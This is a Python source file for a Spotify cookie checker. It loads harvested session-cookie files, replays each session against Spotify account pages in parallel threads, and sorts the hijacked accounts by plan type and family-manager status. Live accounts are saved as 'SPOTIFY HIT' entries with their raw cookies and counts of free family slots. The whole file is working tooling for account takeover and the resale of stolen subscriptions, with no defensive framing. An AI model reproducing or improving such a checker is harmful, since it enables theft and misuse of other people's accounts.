#!/usr/bin/env python3
import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

from core import *  # noqa: F401,F403

# ---------------------------------------------------------------------------
# OPTION 1: CHECK COOKIES (check.py)
# ---------------------------------------------------------------------------
def check_single_account(account_idx: int, total_accounts: int, account_data: dict) -> dict:
    cookies = account_data["cookies"]
    raw_text = account_data["raw"]
    session = create_spotify_session(cookies)

    result = {
        "index": account_idx,
        "total": total_accounts,
        "status": "UNKNOWN",
        "source_file": account_data.get("source_file", "unknown"),
        "email": "Unknown",
        "country": "Unknown",
        "plan_name": "N/A",
        "role": "Unknown",
        "members_count": 0,
        "capacity": 6,
        "available_slots": 0,
        "raw": raw_text,
    }

    em = re.search(r"^(?:#\s*)?Email\s*:\s*([^\r\n]+)", raw_text, re.IGNORECASE | re.MULTILINE)
    if em:
        result["email"] = em.group(1).strip()
    cm = re.search(r"^Country\s*:\s*([^\r\n]+)", raw_text, re.MULTILINE)
    if cm:
        result["country"] = cm.group(1).strip()

    overview_url = "https://www.spotify.com/account/overview/"
    try:
        resp = session.get(overview_url, allow_redirects=True, timeout=10)
    except Exception as e:
        result["status"] = "ERROR"
        result["role"] = f"Request error: {e}"
        return result

    if "login" in resp.url or resp.status_code != 200:
        result["status"] = "EXPIRED"
        result["role"] = "Session expired"
        return result

    try:
        resp_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=6)
        if resp_prof.status_code == 200:
            pdata = resp_prof.json().get("profile", {})
            if pdata.get("email"):
                result["email"] = pdata.get("email")
            if pdata.get("country"):
                result["country"] = str(pdata.get("country")).upper()
    except Exception:
        pass

    plan_card = None
    shortcuts = []
    next_data = extract_next_data_from_html(resp.text)
    if next_data:
        try:
            pdata = next_data.get("props", {}).get("pageProps", {})
            widgets = pdata.get("dynamicWidgets", {})
            cards = widgets.get("PlanCard", [])
            shortcuts = widgets.get("Shortcut", [])
            if cards:
                plan_card = cards[0].get("props", {})
        except Exception:
            pass

    if not plan_card:
        result["status"] = "EXPIRED"
        result["role"] = "No subscription card found"
        return result

    result["plan_name"] = plan_card.get("planName") or "Premium"
    desc = plan_card.get("description") or ""
    sub_desc = plan_card.get("subDescription") or ""
    facepile = plan_card.get("facePile") or {}
    members = facepile.get("members") or []
    cap = int(facepile.get("maxCapacity", 6) or 6)

    result["members_count"] = len(members)
    result["capacity"] = cap
    result["available_slots"] = max(0, cap - len(members))

    plan_lower = result["plan_name"].lower()

    if "free" in plan_lower:
        result["status"] = "FREE"
        result["role"] = "Spotify Free"
        return result

    is_student = any(k in plan_lower for k in STUDENT_KEYWORDS)
    is_family = any(k in plan_lower for k in FAMILY_KEYWORDS)

    if is_student:
        result["status"] = "STUDENT"
        result["role"] = "Premium Student"
        return result

    if is_family:
        desc_lower = desc.lower()
        has_member_kw = any(
            k in desc_lower for k in ["member", "üye", "miembro", "membre", "mitglied"]
        )

        if has_member_kw:
            is_mgr = False
        elif (
            "manager" in desc_lower
            or "yöneticisisin" in desc_lower
            or "gestor" in desc_lower
            or bool(sub_desc)
            or any(
                "card" in s.get("id", "").lower() or "payment" in s.get("id", "").lower()
                for s in shortcuts
            )
            or any(
                k in desc_lower
                for k in ["next bill", "bill is", "rechnung", "fatura", "cobro", "prochain"]
            )
        ):
            is_mgr = True
        else:
            is_mgr = False

        if is_mgr:
            result["status"] = "MANAGER"
            result["role"] = "Family Plan Manager (Admin)"
        else:
            result["status"] = "INVITED"
            result["role"] = "Invited Family Member"
        return result

    result["status"] = "INDIVIDUAL"
    result["role"] = result["plan_name"]
    return result


def save_account_check(res: dict, results_dir: str = RESULTS_DIR):
    os.makedirs(results_dir, exist_ok=True)
    entry = (
        f"✅ SPOTIFY HIT\n"
        f"File: {res['source_file']}\n"
        f"Email: {res['email']}\n"
        f"Country: {res['country']}\n"
        f"Plan: {res['plan_name']}\n"
        f"Role: {res['role']}\n"
        f"{res['raw']}\n"
        f"========================================\n\n"
    )
    status_map = {
        "MANAGER": "manager.txt",
        "INVITED": "invited.txt",
        "INDIVIDUAL": "individual.txt",
        "STUDENT": "student.txt",
        "FREE": "free.txt",
    }
    filename = status_map.get(res["status"], "expired.txt")
    target = os.path.join(results_dir, filename)
    with file_lock:
        with open(target, "a", encoding="utf-8") as f:
            f.write(entry)


def run_check_cookies(
    target_path: str = SCRIPT_DIR,
    results_dir: str = RESULTS_DIR,
    interactive: bool = True,
    progress_cb=None,
    log_cb=None,
    stats_cb=None,
    save_files: bool = True,
):
    if interactive:
        clear_console()
        render_banner()
        print(center_line(f"{WHITE_BOLD}>>> RUNNING /check: CHECK COOKIES{RESET}") + "\n")

    os.makedirs(results_dir, exist_ok=True)
    cookie_files = find_cookie_files(target_path, results_dir_name=results_dir)
    if not cookie_files:
        msg = "No cookie .txt files found in selected path."
        if log_cb:
            log_cb(f"[!] {msg}")
        if interactive:
            print(center_line(f"{RED_BRIGHT}[!] {msg}{RESET}"))
            wait_for_enter()
        return {"total": 0, "counts": {}}

    if log_cb:
        log_cb(f"[*] Found {len(cookie_files)} cookie file(s).")
    if interactive:
        print(center_line(f"{GREEN_BRIGHT}[*] Found {len(cookie_files)} cookie file(s) across workspace.{RESET}"))

    base_root = target_path if os.path.isdir(target_path) else os.path.dirname(os.path.abspath(target_path))
    accounts = []
    for fpath in cookie_files:
        try:
            file_accounts = parse_accounts_from_file(fpath)
            if file_accounts:
                rel_name = os.path.relpath(fpath, base_root)
                for acc in file_accounts:
                    acc["source_file"] = rel_name
                accounts.extend(file_accounts)
        except Exception as e:
            if log_cb:
                log_cb(f"[!] Skipping {os.path.basename(fpath)}: {e}")
            if interactive:
                print(center_line(f"{YELLOW_BR}[!] Skipping {os.path.basename(fpath)}: {e}{RESET}"))

    total = len(accounts)
    if total == 0:
        msg = "No valid cookie accounts found in any file."
        if log_cb:
            log_cb(f"[!] {msg}")
        if interactive:
            print(center_line(f"{RED_BRIGHT}[!] {msg}{RESET}"))
            wait_for_enter()
        return {"total": 0, "counts": {}}

    if save_files:
        with file_lock:
            for fname in ("manager.txt", "invited.txt", "individual.txt", "student.txt", "free.txt", "expired.txt"):
                with open(os.path.join(results_dir, fname), "w", encoding="utf-8"):
                    pass

    if log_cb:
        log_cb(f"[*] Loaded {total} account(s) across {len(cookie_files)} file(s). Checking...")
    if interactive:
        print(center_line(f"{GREEN_BRIGHT}[*] Loaded {total} total account(s) across {len(cookie_files)} file(s).{RESET}"))
        print(center_line(f"{GRAY}[*] Checking with {NUM_THREADS} threads...{RESET}") + "\n")

    counts = {"MANAGER": 0, "INVITED": 0, "INDIVIDUAL": 0, "STUDENT": 0, "FREE": 0, "EXPIRED": 0}
    individual_accounts = []
    manager_accounts = []
    active_accounts = []
    completed = 0

    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        future_to_acc = {
            executor.submit(check_single_account, i, total, acc): acc
            for i, acc in enumerate(accounts, 1)
        }
        for fut in as_completed(future_to_acc):
            acc = future_to_acc[fut]
            res = fut.result()
            if save_files:
                save_account_check(res, results_dir=results_dir)
            st = res["status"]
            if st == "ERROR":
                counts["EXPIRED"] = counts.get("EXPIRED", 0) + 1
            else:
                counts[st] = counts.get(st, 0) + 1
            if st not in ("EXPIRED", "ERROR"):
                active_accounts.append({
                    "status": st,
                    "email": res["email"],
                    "country": res["country"],
                    "plan_name": res["plan_name"],
                    "raw": acc["raw"],
                    "source_file": acc.get("source_file", ""),
                })
            if st == "INDIVIDUAL":
                individual_accounts.append(acc)
            elif st == "MANAGER":
                manager_accounts.append(acc)
            completed += 1

            if progress_cb:
                progress_cb(completed, total, f"{completed}/{total} checked")
            if stats_cb:
                dead_now = counts.get("EXPIRED", 0)
                active_now = completed - dead_now
                stats_cb(active_now, dead_now, completed, total, counts)
            elif log_cb:
                log_cb(f"[{completed}/{total}] {res['email']} -> {st} ({res['plan_name']})")

            if interactive:
                with print_lock:
                    print_card_box(
                        title=f"[{res['index']}/{total}] {res['email']}",
                        lines=[
                            ("Plan", res["plan_name"]),
                            ("Country", res["country"]),
                            ("Role", res["role"]),
                            ("Members", f"{res['members_count']} / {res['capacity']}"),
                            ("Free Slots", res["available_slots"]),
                        ],
                        status=st,
                    )

    if log_cb:
        log_cb(
            f"[+] Check complete: {total} total | "
            f"Manager:{counts['MANAGER']} Invited:{counts['INVITED']} "
            f"Individual:{counts['INDIVIDUAL']} Student:{counts['STUDENT']} "
            f"Free:{counts['FREE']} Expired:{counts['EXPIRED']}"
        )

    if interactive:
        print_summary_box(
            "CHECK COMPLETE SUMMARY",
            [
                f"  Total Checked : {WHITE_BOLD}{total:<12}{RESET}",
                f"  Managers      : {GREEN_BRIGHT}{counts.get('MANAGER', 0):<12}{RESET} (saved to results/manager.txt)",
                f"  Invited       : {CYAN_BRIGHT}{counts.get('INVITED', 0):<12}{RESET} (saved to results/invited.txt)",
                f"  Individual    : \033[38;2;147;112;219m{counts.get('INDIVIDUAL', 0):<12}{RESET} (saved to results/individual.txt)",
                f"  Student       : \033[38;2;255;140;0m{counts.get('STUDENT', 0):<12}{RESET} (saved to results/student.txt)",
                f"  Free          : {GRAY}{counts.get('FREE', 0):<12}{RESET} (saved to results/free.txt)",
                f"  Expired       : {RED_BRIGHT}{counts.get('EXPIRED', 0):<12}{RESET} (saved to results/expired.txt)",
            ],
            border_color=GREEN_BRIGHT,
        )
        wait_for_enter()

    return {
        "total": total,
        "counts": counts,
        "individual_accounts": individual_accounts,
        "manager_accounts": manager_accounts,
        "active_accounts": active_accounts,
    }


if __name__ == "__main__":
    run_check_cookies()
